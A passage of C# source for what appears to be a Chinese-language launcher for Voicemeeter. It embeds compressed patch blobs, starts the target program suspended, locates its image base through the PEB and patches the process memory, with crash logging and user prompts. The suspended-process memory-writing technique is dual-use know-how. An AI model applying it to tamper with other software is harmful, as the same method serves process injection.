            + "cCCFakM9rz6EaTHYE7AE9Nyvf13L6Mce4/oGgdXIaJwGZ8J0CL0MR8JO/hDmAYq8Fzx49pUTh/Ay9hvgvMwmacBkQF+ZVofVS5im"
            + "n4ZpnARcok7WofcoM3VZg3GzJXVoCbM3vmB5HfpmHMVHRkBfU4d7tZCjjxRUWphxGNEHb2H96sOIPpxdR5T3KbnB83xIom8xj0sb"
            + "bhW1RXsm3TPu0wG36TBe67eKOm50nvVbJIUbN79UViqNHsasiIcKRW72v1knfbpnPvUI65H9gTFoylRHhD7RHGkbLjnCWosh+yn1"
            + "EYzomWUqrr3fPqosZ6LwTPdMzRFEgDb9Y8YuuMBM090zDXdiamOTLNdNR4R7wzPZPaPkGdU9g/sQPYIeOwwhA1eg4sAt5bUjWDvg"
            + "2lf+wMboR+pRnCm0ERlH0Ut4WoS93Xal5Chquuxtl5SKo/Gbiq6oOoprgCS+hvooFh5du+WK92rbJfNY26VqNon6D5dr/VGsO/B2"
            + "pLf0w5zAlmqO4oXiNQedRleBCo0l1yXPUdxCsZz1EBNHGU709eCdt32q/cHbxn+X0YB74msJm0HQ+C5GJRRxy3X+XTxz3TNtl7zt"
            + "+os+S9r/ogIkEweJ6HkPFQBn5w1oeCPvsSoACUvJifcwULgc4aEJrNn3sF0KfjsUoreC+bo1AFz1+xgwlDM0vFBVtmsbnM330UBZ"
            + "eVVOLJDa9+Pvy/6h/pkYqFRZwyThiDfUNeafTpIoPkDzax5fuPTlLWW78Ul49kLYGfkAW0ioUu0ab5t7xna63UP9kWUt2srtrCTH"
            + "8DTBTenTGB3GL5Rpx3A34T0OGcXdn1mmlCTz6F1H2xNl3jEEiv/KNcYVPLJCqTqGceDhFVJx+zEhFdGI6RjWJliKW7mimPPprW7o"
            + "II4JpzdwCrql2UY0s3ZZITeisQaggFU3sZvDMPCRkpa62mTSfiq1OZ38E113d9nm0p2lpXtLK7jY2yRWj2XNiE1BEU0y/7eOy7G4"
            + "GprRPy48A7tp+jDuH5DQ5ULbEPmQLacJGEE08SHmX/9ckL9Vs7YD9x3uxKRerbGDPYwj7mswITDfO27qwJVAkUvym6fsf7ydzUlc"
            + "H3kG/ZawUzrLJsLLL1kjzYRsKDPJbImJpT7tTnT9xuMllPwFDSTUfibZGU6yVI79u7TGhOvfrgDBoobGhNkCH1uE/s5hwpihoact"
            + "gsBXRpke3NSxPtCE9wEcK+BwknCE72GdvpQzo5+Qoj7+7IDMjIDZT1mugyuhfp7PN+PJBhbrOeCoqc1CI+8/5bWGh+191hvVjNU/"
            + "267xWXl/15fO8QYztizMQbDF0Vpesfvxl/fu3b2r0mHG05EkLd5bUbpxJ0V9TVnpKxNmhAwFimoFF5oOjNsiw1e5pVmqrKU0rNRO"
            + "bJFRQb6Ya/f7rF6bba5zzD0T15F14hpsbXpzLMQjMnLKYnHDG0/VifkLYveF/huinTe32s5TlXJmwRzoCkIDbv0B9wxOovFLd5e0"
            + "4Q7i7ITYcbv4fjkeURRPdOJXFxBzT+yt2PHvT8plDz8pl9PfbPE6GZY/q5m0ZP6f1UxevdqCqWv/uutTcAxmSGnE9Rasc4Of0Xat"
            + "XT8AuHMybsvjWyu1Fjx/odG2SwNjDhMkg/bb8PWBz7023oJ9BdtMEECXpm+yaXmr6InDzi2m5ZRVODnBUVqqWYsG29qFlrB3c3w4"
            + "bI4LJF348oCPa7AqfFixer+H5zcV5nfhWYAvdvBu1epGtJD5XZhDyYtD60CboXb/SVqkpBk2rE6x4wbuh3mo6DaMtHcSWvVkaVOL"
            + "iU0BWHzukSDenAPf3y+P3pmfrbBjmE8/sqpvbvBKXF19R3a2yR4/q9ytU6J3l2VLHHhKOZsucC0+Ic+BV0cyL7uG8dodI9G4XsPt"
            + "vOxyJ7t7oWggqybBYIes3hlv/cCVRqdQa8POcK/rHLB4puE5rbND8x9lFmDILEw54w8DUCcutABkzILEFbcABU3hQgswZBbyXfFn"
            + "CaiXMAtAxixUu/CegfIId7gPFXJysuQv5e/jXqXdjYmxFIqs7BjL40M85Etys3JivIgPl84si8/jUSl+6cP3DZ7HTYXOPNZYw103"
            + "wWNqABuu73hTXh7ADxX6eXaxy7nwx74xo+u2UpToEJpaGgPswzy9sqGJpDHVBNknQxohfPmtD2LqwgdvQ9DQDx/mY3eDKYhnMbY8"
            + "qJhbR6AQRoKJBgI6AWCF0glHG4jLvZM6f8gFt1iYN7rg6AUn4dR1G7qCTS1pw+gPHDhhomZYSJTYJaMIIyrJEUFl8ITxoNNuSLaV"
            + "c052XoXzBecsGkaT0IIBC2rCJxgiUPhx+xPEEz6vGrT2UUcUOgCqlvcJFgGDoUsDfIGb9sQCaJayZTkKbmiuzdbAaPniRblIc8sY"
            + "LaOPe6A1lKaLKR5lYtlyJJfkstkmgZQx5bwnkczNkSHpYeTiJWyu6jeMpJUXyAglKf45ChlQErlsZ2VejoImlFSdvwCOdk6OPEnC"
            + "klRKCsT+1xaI/U/7rdj/ht+KHOaeEjmseUrksOxpkcOmp0UO5xXezWFPISrmCD6piu7uf6SIqcrZEuoVSC5SMH8mBHIxW7Fcxchs"
            + "5t4sI7MVbJmalYxczEylrmKkEHg9I+WPMlMZxYzMZaYaBTKbmcpbLUbVs1qMquoZMaqRZ0SoqteIUJ1YI0K1fK0I1dm1IlRrSu6G"
            + "auqzIlTrn707qhnPiVBtfE6EqmSdCFXtOhGqivUiVB3rRajmPy9ClX9ehGrJCyJUoy+IUC3fIEZtdoMItRq1CLXUjSLU6jeKUMvY"
            + "JEKtcdPdUJNsFqGm3Xx31BRbRKg5tohQyy8VocaXilAr2SpCLbpVhNr2bSLUpraJUKveLkKNlIlQq6UkvaOEgpP2IlK5zJD2RTGi"
            + "ipdEiDpeEiGav0OEKL9DhGjJThGi0Z13Q3T7LhGiU7vujmj1bhGipFyEaG25CNG0PSJEG/aIEOUqRIhqKkSIyipFiJoqRYjm7RUh"
            + "6tmbjKjq5WRE1VUL4N6BrxjwuIP/62CfXSao4OdM4B0ZamJM1au31IFXxXVD/TukF8mWML8mGJ0jE9Yufw1pirlQ0RidK89h9mpe"
            + "x0WXyHMVCK7PbZ2WcjXIpCgib1E1jUuqYcwlguKiagqUVPafYvdMlL6XlTFBi64szXvjlmJH6TTmdGwBakCqelPse+RNse/q/TgN"
            + "fI+5QC1KJ/aLQwBUpeW/x7mK2H7NUvqnzFFmrOYPC+ASl2fT7ReswcLS1LeYYs4ioRLXC4zcWFLJahfEmkJ406neQRKG0NlMUZL2"
            + "ZeZzjsvw9cv5Q/c3WfUHUAU+FHmDPmvGH5GEZwp9K8obRWS25GAyuUgrInOmaqG9SskkMpJNymiHtJD+7tu3v8F2QPY2NDS3iJRr"
            + "d29trYMGKGX7yol6jkjIQySL/kpJpA4+e6Z8uqJkXfGGwlUcKSQFZBn95Qi39Ufrswj88PXwhElpXPW7ujsrqBtusbKGPE6WkiKq"
            + "VHh41+tMSfVukpU7KZx7/44ukg8wpJjxi6UjG5i+owmavBSIMFoKkaqa4aWbEi0d3lG8iWz4U13pStuBnzyrpAqZpJJ4muHxlrKU"
            + "FFP3VxBgg/ihbY+s1qwiLRjCO5s4ElPgCFj48arCw5+89ov64nolUVElCUn52erSl2D276mnvyqaLj32X+CvgnJA7bk/nN/0p7rr"
            + "K6XE0XKLP9dF/qS2ppMHYMlfqe2vsWVgcTkRu3B9pZLkt8LTKmWo6uHVsPj0C+frlKSGMUEDZmTS/VYSbSuCAkzVkeUvKEm0FVFd"
            + "QzWYReb9bCt8P07JLHpse+pxHIa2/XF1xnE0WUh3eTlVTX9dRxdXHMd0k5DIB60HwHk5ZlcO3Zvq47g3CdFiKsymgobj0MynPEXj"
            + "iJkxHUfPAC7GiB5HzxKxMrbkBG4TwJgMxH+8emAtjfkEOnjk3Xso8r2Hl2x/q5JaZjPW0rwsFHbt6wp18X0v3rtBSchJXHbBBv8W"
            + "xmhsh0dFChwKODGwF7HDMl5csk5ZxLIr2g7fZTBdQTVZbWHR/iqYqu7AdR/aBko3ip5Z8VbpdBFH7sMfBT4sUzSbVes+KPFWac/G"
            + "sxiSxHYglvVRJgATYkG+T7D+2ibZqmQkIIdS/YjvPfVfbYqleXQQ/ruBZtue/9GsSuUx6v59xSumSkBDgs/CJAaHCeMIiA5XYvXZ"
            + "AAINbiWYXDCOCTCrXrAdUBbB6Umo/D9sFIAJVSYAAA==";
        internal static readonly string GZ_VM_X86 =
            "H4sIAAAAAAAC/31ZfVRTV7a/TK3V1ra0hZRpbed2WkZiAROMSDOuWdKx83CNH1Qdy3t1tUwLLbza6qtMh+Xzdfij7w1r7Fqlq74p"
            + "bX2tCFOj0gr5wEBCEpIQQr4ISQiRpTWlSJGAgnyr0Hf2PjfJvagj4jr74+yz9+/ss88+1y0fJTErGMbzHZu7c/N2tmO+6cwewkoU"
            + "stSjnokKwv4Vw6zGP6zH2mjQtaguWfvUg0pd7w9sWmrpmtRSMRWvLvkkibmX2LDqF3zd6sFAn4IwljGMRq+aBmNLjsRI97CqM5GQ"
            + "jzCMX6lfCGo9Nl93Y616UNXZ/PVTOURyH8MA16MGbmZVdKo9ApbGjnABnFXo/YEQrPjB/2IAMEepc0z6+9ROlct7rZ6wfyFk+y26"
            + "Exm9x5Xf+x1dA0pdz7z9bP6nScwDDOMdNXYG6/R1uivGUw59xae4iHvW/GNbfasfWHWfoss984G+s8edbntXsK4j0jGRmZnpIpIH"
            + "qUT9tWlUF9KqCTdMuI9SP1tPB+scl9WD9ggs3ThKpEnVuOrZBc+4bQZmQGjphJnCMB0R/YjysvW6xup36Bda3F0j/q/NEd21Q0Sc"
            + "xDAvlb5TtO/PB1hwDmbJ2dTSAWou0Nd1EUwqdcZOv0X2Ge5JPLJ8wljCMDDc8xlF0aexumc1wz1O3Yn9lAVSX7+7H0x/+BlCD7EC"
            + "eZ4a9Kh7fJpWCCnvc5wCQ+24oxV0tJ+jJzRQr9oecZxoOJ/yBXpu/9E75Ag2nYElqFe19RuI6GmIWdNh1kdd0Vh/CZ5RnV/6VJZB"
            + "Atleovkkw+jG7TWADSzaGzx7Q/2t8niPyjWnae0yn21t+AJd1NjV8wQW1hIxfYEhdAZaJsCnECGXMowj4LcEvSOEWE59hXyQM0eT"
            + "mHsYxjXZ02qOyBMpRdGXs0dxoq8bnE8nxMMMo1UHbVQ5TT/pmmu4JN5yFKOHXNXbnD/orkPylUSZquk4s/Iot9fKyxA1DdWn0ljZ"
            + "HS/8ywvbXEcxjq6Aw0AdCB9FqH0LyhD4qgkFz05SFjcVHdvyf3h6ICJ2DYucL9FVGKqOOwJqj2Pe162q7/rO9CUCAwLYopKvYiSc"
            + "w4avYocOzuv+Y0g2DDYaSLod2FuLYHg7bH32nrI40TZXESc8lyrjhNN6hDdn/licaFpQxAmfLkwJx7dNCwHzSJTw6QLm2VrMXse3"
            + "ATNTh0NDe8C8gg4bnAFzEh3aLgbMK+mwbS5gTqNDpzVgltChfT5gzqFDWGQTHcISeScQLEixzjmNydvedRywkbP7T2Du0cwHEUG3"
            + "c6hRa+y0nveooUSQBK07gVkOs6FSdszG59uJ6H6ShWSKR62+ZjwFBYLwHqI8X3evvlFrcHtnCJ9RYGaAGU1jR4Oys3vO7IibkhBx"
            + "MsModcETqqDGSsVQA9i8g/lU5lE3KXyXNFbqhXrCWwPHR3GH2KoUWD3BAzqBsusVWNXAvU6vRw1iqHUKjBEvCup5oE/5j7PtRMSe"
            + "xHSkXNtk05maWtlJTEcaNrDkeSd5JQQvn5NoUDXl0OvOxC8g8KH8JFZcIRDo3FEi+TnBADnsBlYqkUjkxB/PKYqDiVvlOyiDupBm"
            + "JsT3DfCvqV1yGsNOLc07SCZ5dOQfwOWZ05jpEBO7O3ezLE7C5F2UNOuDNiLdXhQnQVpOyAySlme0g3I2VqYV3vbumq4rHjX4t4rs"
            + "m9rrtXtaPMpzvTOrnrKexirjGFBN56aWHq3HDQQPYfXtrDEUtFkGGy4RfLX1WK2cU8QzEnCqtR4XR/o5SaqXR65fl3qeR2ZLUod4"
            + "5DpJ6mQ9Qhv1sXPON9k5FLSQVRK/SWKeiEv8X/stvsk2oz8CAdpOt4DOxm8Q/qiOecLoPPujb8HZytko+gavPr71KIBEWnmr1KyH"
            + "9VGqVmKang22DygVXk88IwNEIKIC9vc7WaFwNj7LN2nTxAXPaFAQXQxm+VWdA7aZXVoExGdTzXfXBMZLtJggAHwU8kNaPJ+4F3xn"
            + "q7SY1G6nappUAXtN14285iTmboaRSliPbhc3ziLjQh6/hMff34w7mS0jY22N5ocKSq/N4ugqqot0NR1nge4xzkY2GSuasWrlkOGS"
            + "Fpy++/ncbSzc/kdaMBbdXK/e0agfSCcFm2ml5Zxci46mxrE9rRiaSd0bgMqRGf17qBVvKrx1bpD6QGar26pbcb8cPeSGRSaIYbGM"
            + "3+bl7lJTy73BlnY5662x88mg9zyfVE+MteK5pKQrpJ5YYkAGNFSrXN97u1cl8RiGM42KVSYDWoBOMFDXOeSlpFap7QBygJOG9d9Y"
            + "bqhsY3GyUdt7nDFSZXJNg/IKSkKzAORKI+5jIGSPAElyL92IVRqotlH1oAeq9EY6qdOgmgd+gQlh79K4VXlmrFxNV9z99Kw2f209"
            + "Ty/jBjO9aEhuaM00ILWpJqhhjafkLgGjOSQPm2nuEgbgS3TYtLwXCsTym4sEzSFOsNKCpWvr5k2bWZBCeSGu7rFgHnSZfTqfiv3N"
            + "b/ZSesMGtrMLWB9QGqfBIThqQS+DoaBFa8GNR5FjwI6HXe614O3rUcMBCfM0YDLALZ+0YLnipqmmYRqbBi6J5SlW9B5l2la9P2Y2"
            + "x4qWMF1jC26xom+aPnxV+FR7rLg5GSx5laBShqsdNwK8hfVX2hB9OKymsNctZ7suegNpqtrmQfGGxaLGsDlim7Gd9tkKbHiPLxad"
            + "vdHS7tGlbf3j62+VFosrbJgGsVChqhU5aOt82jx/yEGbYo+vH7owq4NrDJtDjT0uqubrNp4KODCiP2zKZ5ucxj55mIqCM20zkw5E"
            + "gHT5/ZpWuLG0020zy5y3YbJObpLuusTJXRT2SNuMfBOl2mZwH3Y50WOTOqBmN+ez4Ja8xInFAu55+X46Rj/K6Uyub6hyopfwlgg6"
            + "2ozyY1TTamwclmudsauJrBiga4AktsaAEyuNskk37phoHG7ubxy+SScR/+E2TXRhoYHHIrmW01mOLU5z4Q3iaPZbNNbN+WiMX4jy"
            + "XLiFQjltGopcFCfyXHDMGy403HQ0eq8dceGeuGuDzSC46caouKqtu/6MB89c20zjsKNJdcmt29OFCpBMLCTipBcVAGfLDehwl3TT"
            + "Yw8JS8jEbgwUbkN4WQKL7cb+yH+1O0Cugebreh9wK7oxYKhfaDgjv/SdN8nZPEINlO5/TxYNpK479qB0djtnoqASZROVBEOOQGu/"
            + "Z5onyfOh+d3PZ+T+qah0H74B2weClrAPe0YoS00KR6NtxnC6yU78kWSufYN9+8ASP54muBrdCo1J84M8yY+7CQ9wyCj26dRSeRqf"
            + "Ry430o/IN/oRKO9laz+7ec12eb4f48DDy6VikZ9LRTRS78faBEuxL27fybpVehtx3OrnTq/vFLRH4QCaeWnTVrZXofdBASvsoVeF"
            + "2lUvJ6VuL580nrrZg4Fv3kYyyHPVNBp1ujCIi7PBGdiq9AuxxYGEnhWagC0XqC2FTwOigguYXM45v3expmQYNxVuOF7nlTdMn7kh"
            + "2yRM8M13DBYO40qgyO7eV/p68dvFxWXF75YR9uO3stk0a729y6MLWsTVdCK84/ga9ZQNNYTPtg7TvCa9htKp+ccYIR8jgQSazvCd"
            + "YdNypdiNi1MiuP6tChAsamyMYCrApxOuW9sVwZihPScXPseX76d6cO9yeh9EsNjDmQEOmxYMec20bxcrIugn5J/b2+5SRxAw4ynd"
            + "dXAl4PR6XRE8tsCiHQSco3CEa8s9pxz6YI+xU39jlrKcs00Kt97raf3RMpg0gg0IdRBssaRQv7vv+T+Vle1758CGEUx9nnRn2bvF"
            + "f3yboL67tPjPRSMIGQpyynPYwLRv0BDqmWBzM/MzcyGsEWx4UUG6jm3yuPUOg2Gupd82E9NR0DXo2uRayMD87z2l09ngxWYl4pVU"
            + "bBtw3hDsfHOd4SJRGaAWmn2tfmin9Tdxz+CYaX60tYpXjN4qzoqLZbeKn5bi+UPxnlH8hgJi9rdl7+599ndSSfrvpFLymyVcp/Kf"
            + "a/KWVP9TTf7q4VFMXeNI6wVwDGaIScSzo1jEur4jzVeTygW4sxK26Pk3DiRdwfMX6GscdvWbtJAMDVeD113fOwyyK9g00M0EAfRc"
            + "qhpDQ/pVwYOFnltMy7yr3Mnx95E6TPsvwi68ipawMTOd7GmOCQ5dxXcEfCqDVeEzid4xBY9pIqy+imcBvr/BK7RB2dtAuDljmEP8"
            + "xaEvIJ1Ok+cEKfrigjGsTtHjBu4HvWRi2RhG2hGBxpsvrakdolMAFret14/XomvqaemK8dvyswrGMcwta3Z0znWNx9TLb8vOso7H"
            + "ziq7eMrInWVZsmt4SlmD0jcZm7DlGt4LfF5WJeU1mXrDMb1jt/KyUqboxQpFA1nPxBn0kMmmYn0duLJpiqu1QUuww3oeWHuphv20"
            + "0gitfDm1AENqoXIq1uaDejW1AGTUgiluAQqai1qAIbVwfir2yAD1EWoByKiFFdN4z0B5JPtqX0AFmSxT+lbeQfYQaV1ClJWTk5kV"
            + "ZQ0tIB7S9dmZsihvdgGXTi2NMhQJyaAUu9Hha4We8MimQtsd7ZrhrgsQ9kOUDXdzrOPeeFcyfHZQzdNbW8oGv3X3a6y3lKL49V9T"
            + "u5/MuY/ex9Ahkpg2LUnGD4AkQviOm0/IJPr5Wu1XO+Eze/RuKCOiR2hfiF92iEpzXS8UwiNEEu0O4JonrKq7kxmWdAejHRGlJ2CF"
            + "Wyzo1Vjh6PkjcOra1K3+mlrr3egPHDhuYv7SZJoo0UsmvBRR4UcElaHonmQ46KTVkbzBWiItE3C+4JwdugdNQn8FLCj1yzFEoCDE"
            + "I8sRT/hYqm4w9pnC0AHAhxbCJ0VArW5VAJ/jhkaSoRPKkshy2O65RkPhKNLSdWuzkR7iaAl5qgO9/woulvMcFc9Scn02nV1xlZIS"
            + "qrxsDMlsmQTJKkquW0/npoxTklReII+NI/6yHAlQaVLJ2wc2ynJIQonTriXD0ZbJpDwJTVJxwzWh/zkTQv9NE0L/8yYFDnsnBQ4X"
            + "TAkcDk8JHC6ZFjg8Nn0nh8tnUFHG+cTM3tn/ylmqKqVLJM4huTaH+lPNkevoiux1SmZR9xSUzMqhy0huUHIdNaXlSC7wjTeRlD5H"
            + "Tdk5Mpuayp+nZBY1FZpflBULi7JiYVFW/CRAdfYnAaoV5GbiobosQcRHtYojOVRTfia6A6rHfibio5p2l+jOWXGXiI9qzhIRH1UT"
            + "R3Ko5t0t4qPqpWQU1YKlIj6qYY7kAi+5R8RHdYwjOVTLl4n4qDLLRQLUKpeL+Kgl3ivio1Z9rwA19j4Baor7BKhJVtwJNe0KAWob"
            + "778zavb7BajlPyBALfSAALXCBwWoDT0oQG1/ogC12UQBahUPCVBb9rAAtaqHBailPCKCO4orOMcolU0NpSUJEW1IEiCakyxA1JQs"
            + "QDRPJEDUKxIgWvDonRANPypAtCTlzoiOpQgQLf+5AFHmMQGilY8JEE18XIBo9eMCRNmVAkQVKwWISp4QIKp9QoDoxif5iNqf5CMa"
            + "+oUI7h34RAGPO/ifC/pNpZAVQQ8FAkdvdw1lNqQK8c/5lUhQN0yUXitZzx21VUjLJNzaXkoTzKmjBWlIZ0tl1F44DRddL83OQXDd"
            + "Nv20uESMTIIi8taWk7jEY5S5nlNcW06AEpevFrrHPCuCKxDKGKdFVhZXPit0OjFdBDcyOB1dgBgQV6cLfWczhL4rMnAa+B51gVgU"
            + "SzKFIQCqYm0mzs2J7tfGNSLoCmAdasxOGA/BjpHt56zBwuJ8CVWUreUqcYhjZEeTqlAqijaF8KarWIskDKGzWSYTQV/WfN40Cp+2"
            + "LDfbrmRWyVAFvgI5/G59yjok4ZlC3orSYwIyKy2bT65tEJCyLQZ4GSSkMhImiyklHVIG+T148INqw+FKA7xcFonkL+1745AVev2E"
            + "kheHqlgmjVnNZJJfMaOwwjfNhAvbC17e+erWHSyzldnMbCK/LMO+sWRPJgM/H7bDEybh2I7/+uj2CnbXIiu7meeZXGYbUdr68Tt/"
            + "oUr1bp6V2ylMdt/WxSQfhhQ1fqm491Wqf7QH2uEEiDBcDJGmBOGlmxAu7tm78zXm1U8+Kn7RcPief5UThVTmAPNhEB5vCbnMTuL+"
            + "dgbYIF795ppdih2mIIbwt9dYJqrAMmBh6Y6tH597/7GqnVVyZllvEnEsYcWu4rdg9n8TT3+9bbr4qyPgbw7hgNq//c/F1z756PqL"
            + "Yqa8d5E/1wX+6In4GVjy14XG9+kysLiUEbpw/UU5M9sLT6uE7vfSd8Hi069c/EjOpIeQCRowI5Xst5zZFUJQgJn/9xdekTMVIUR1"
            + "N9GgFqn31SH4OJyQum1DiYIOA29+uEtNTW4lu/wCUX3kL0qyeCCE6ZbGhL6sOwzOSzG7ZLA353Bv4qJ1RJhFBLJz8KJJ+D2JI2om"
            + "/xx6BnBRRtk59CweK2Vrz+E2AYx8IP7z0OGX5MyKPnTw758tJ8h3fLy+5K8H5MymPpzxEsnLrdyujbxbuPOpf3/wVTlT2YfLJr/q"
            + "KaKMgstJRCkBDgWcGNiL6GEZ3Fnwsnwbza4jl+G7DKYrqPLVMrZ98B5MXTaM665+E5RubPvD9r8WT29jmafwZ2ASnoUJitfzX/6y"
            + "wPGebCaWxZAkhsPRrC+iAjAhFJQtcNbff02yg48E5BD7E+K7vOrya9E0P0/ux6WQbf/xuWIHCRiidh7cuX2sADRW4rOQx2AxYT68"
            + "K5l/uOKrm4jgAepWnDlEmCvjzPdeMRyWb4PTE1f5f82j/1cjJgAA";
        internal const int POTATO_X64_COUNT = 984;
        internal const int POTATO_X86_COUNT = 980;
        internal const int BANANA_X64_COUNT = 671;
        internal const int BANANA_X86_COUNT = 668;
        internal const int VM_X64_COUNT = 489;
        internal const int VM_X86_COUNT = 487;


        // ===== 崩溃日志 / 诊断 =====
        internal static int LastOk = 0;
        internal static int LastTotal = 0;
        internal static string CrashContext = null;

        internal static string LogDir()
        {
            string d = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "VoicemeeterZH", "logs");
            try { if (!Directory.Exists(d)) Directory.CreateDirectory(d); } catch { }
            return d;
        }

        internal static string WriteLog(string msg)
        {
            try
            {
                string f = Path.Combine(LogDir(),
                    "launcher-" + DateTime.Now.ToString("yyyyMMdd") + ".log");
                StringBuilder sb = new StringBuilder();
                sb.AppendLine("[" + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss.fff") + "] " + msg);
                if (CrashContext == null)
                {
                    CrashContext = "启动器 " + SplashForm.PATCH_VER + " / 系统 " + Environment.OSVersion.VersionString
                        + " / " + (IntPtr.Size * 8) + " 位 / " + Application.ExecutablePath;
                    sb.AppendLine("    环境: " + CrashContext);
                }
                File.AppendAllText(f, sb.ToString(), Encoding.UTF8);
                return f;
            }
            catch { return null; }
        }

        internal static void InstallCrashHandlers()
        {
            AppDomain.CurrentDomain.UnhandledException += delegate(object s, UnhandledExceptionEventArgs e)
            {
                DumpCrash("未处理异常", Convert.ToString(e.ExceptionObject));
            };
            Application.ThreadException += delegate(object s, System.Threading.ThreadExceptionEventArgs e)
            {
                DumpCrash("界面线程异常", Convert.ToString(e.Exception));
            };
            Application.SetUnhandledExceptionMode(UnhandledExceptionMode.CatchException);
        }

        static void DumpCrash(string kind, string detail)
        {
            string path = WriteLog(kind + "：" + detail);
            try
            {
                MessageBox.Show("启动器遇到异常，日志已保存到：\n" + (path == null ? "（写入失败）" : path)
                    + "\n\n请把这段日志发给杨爽，方便定位问题。",
                    "Voicemeeter 中文启动器 · 异常", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
            catch { }
        }

        internal static void OpenLogDir()
        {
            try { Process.Start("explorer.exe", LogDir()); } catch { }
        }

        [STAThread]
        static int Main(string[] args)
        {
            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);

            InstallCrashHandlers();
            InitTargets();

            bool autoStart = false;
            string exeArg = null;
            foreach (string raw in args)
            {
                string a = (raw == null) ? "" : raw.Trim();
                string al = a.ToLowerInvariant();
                if (al == "--autostart" || al == "/autostart" || al == "autostart") { autoStart = true; continue; }
                if (al == "--settings" || al == "/settings" || al == "settings") { SettingsForm.ShowSettings(); return 0; }
                if (al == "--license" || al == "-license" || al == "/license" || al == "license") { LicenseForm.ShowLicense(); return 0; }
                if (a.Length > 0) exeArg = a;
            }

            AppSettings.Load();
            AppSettings.SyncAutoStart();

            string key = AppSettings.Target;
            if (exeArg != null)
            {
                string g = AppSettings.KeyOfFile(exeArg);
                if (g != null) key = g;
            }
            if (key == null || !Targets.ContainsKey(key)) key = "potato_x64";
            TargetInfo ti = Targets[key];

            // 启动画面（开机自启时跳过）
            int sec = autoStart ? 0 : AppSettings.SplashSeconds;
            if (sec > 0)
            {
                if (SplashForm.ShowSplash(sec * 1000, ti))
                {
                    LicenseForm.ShowLicense();
                    return 0;
                }
                AppSettings.Load();
                key = AppSettings.Target;
                if (key == null || !Targets.ContainsKey(key)) key = "potato_x64";
                ti = Targets[key];
            }

            string exePath = (exeArg != null && File.Exists(exeArg)) ? exeArg : FindTarget(key);
            if (exePath == null || !File.Exists(exePath))
            {
                WriteLog("找不到目标程序 / key=" + key + " / 期望=" + ti.FileName);
                string def = Path.Combine(@"C:\Program Files (x86)\VB\Voicemeeter", ti.FileName);
                MessageBox.Show("未找到 " + ti.FileName + "。\n\n默认路径：\n" + def +
                    "\n\n请安装对应版本的 Voicemeeter，或在「设置」中改选本机已安装的版本。",
                    "Voicemeeter 中文启动器", MessageBoxButtons.OK, MessageBoxIcon.Error);
                return 2;
            }

            // 已在运行则询问
            var running = Process.GetProcessesByName(Path.GetFileNameWithoutExtension(exePath));
            if (running.Length > 0)
            {
                WriteLog("检测到目标程序正在运行 / 文件=" + exePath);
                var r = MessageBox.Show("Voicemeeter 正在运行。\n\n需要先关闭它，才能以中文界面重新启动。\n是否立即关闭并重启？",
                    "Voicemeeter 中文启动器", MessageBoxButtons.YesNo, MessageBoxIcon.Question);
                if (r != DialogResult.Yes) return 0;
                foreach (var p in running) { try { p.Kill(); p.WaitForExit(3000); } catch { } }
                System.Threading.Thread.Sleep(800);
            }

            STARTUPINFO si = new STARTUPINFO();
            si.cb = Marshal.SizeOf(typeof(STARTUPINFO));
            PROCESS_INFORMATION pi;
            string wd = Path.GetDirectoryName(exePath);
            if (!CreateProcess(exePath, null, IntPtr.Zero, IntPtr.Zero, false, CREATE_SUSPENDED,
                    IntPtr.Zero, wd, ref si, out pi))
            {
                WriteLog("启动失败 / 错误码=" + Marshal.GetLastWin32Error());
                MessageBox.Show("启动失败，错误码：" + Marshal.GetLastWin32Error(), "Voicemeeter 中文启动器",
                    MessageBoxButtons.OK, MessageBoxIcon.Error);
                return 3;
            }

            byte[] blob = BlobOf(key);
            bool patched = false;
            try { patched = (blob != null) && ApplyPatches(pi.hProcess, blob); }
            catch { patched = false; }

            ResumeThread(pi.hThread);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);

            if (!patched)
            {
                string lg = WriteLog("汉化未成功 / key=" + key + " / 文件=" + ti.FileName
                    + " / 命中=" + LastOk + "/" + LastTotal);
                string msg = "汉化没有成功，Voicemeeter 已按原版（英文）界面启动。" + Environment.NewLine + Environment.NewLine
                    + "多半是 Voicemeeter 刚更新过，补丁还没适配新版本。" + Environment.NewLine
                    + "麻烦告诉杨爽一声：该更新汉化补丁了。" + Environment.NewLine + Environment.NewLine
                    + "目标程序：" + ti.FileName + Environment.NewLine
                    + "命中条目：" + LastOk + " / " + LastTotal + Environment.NewLine
                    + "日志文件：" + (lg == null ? "（写入失败）" : lg) + Environment.NewLine
                    + Environment.NewLine + "点「是」打开日志目录。";
                DialogResult dr = MessageBox.Show(msg, "汉化未成功",
                    MessageBoxButtons.YesNo, MessageBoxIcon.Warning);
                if (dr == DialogResult.Yes) OpenLogDir();
            }
            else
            {
                WriteLog("汉化成功 / key=" + key + " / 文件=" + ti.FileName
                    + " / 命中=" + LastOk + "/" + LastTotal);
            }
            return 0;
        }

        internal static string FindTarget(string key)
        {
            TargetInfo ti;
            if (!Targets.TryGetValue(key, out ti)) return null;
            string[] cands = {
                Path.Combine(@"C:\Program Files (x86)\VB\Voicemeeter", ti.FileName),
                Path.Combine(@"C:\Program Files\VB\Voicemeeter", ti.FileName),
                Path.Combine(Path.GetDirectoryName(Application.ExecutablePath), ti.FileName)
            };
            foreach (string c in cands) if (File.Exists(c)) return c;
            return null;
        }

        internal static bool ApplyPatches(IntPtr hProc, byte[] blob)
        {
            PROCESS_BASIC_INFORMATION pbi = new PROCESS_BASIC_INFORMATION();
            int ret;
            if (NtQueryInformationProcess(hProc, 0, ref pbi, Marshal.SizeOf(typeof(PROCESS_BASIC_INFORMATION)), out ret) != 0)
                return false;
            byte[] buf = new byte[8]; IntPtr got;
            if (!ReadProcessMemory(hProc, (IntPtr)((long)pbi.PebBaseAddress + 0x10), buf, (IntPtr)8, out got))
                return false;
            long imageBase = BitConverter.ToInt64(buf, 0);
            if (imageBase == 0) return false;

            if (blob == null || blob.Length < 8) return false;
            int pos = 0, ok = 0, total = 0;
            while (pos + 7 <= blob.Length)
            {
                uint rva = BitConverter.ToUInt32(blob, pos); pos += 4;
                ushort len = BitConverter.ToUInt16(blob, pos); pos += 2;
                byte enc = blob[pos]; pos += 1;
                if (pos + len > blob.Length) break;
                int term = (enc == 1) ? 2 : 1;
                byte[] data = new byte[len + term];
                Array.Copy(blob, pos, data, 0, len);
                pos += len;
                total++;

                IntPtr addr = (IntPtr)(imageBase + rva);
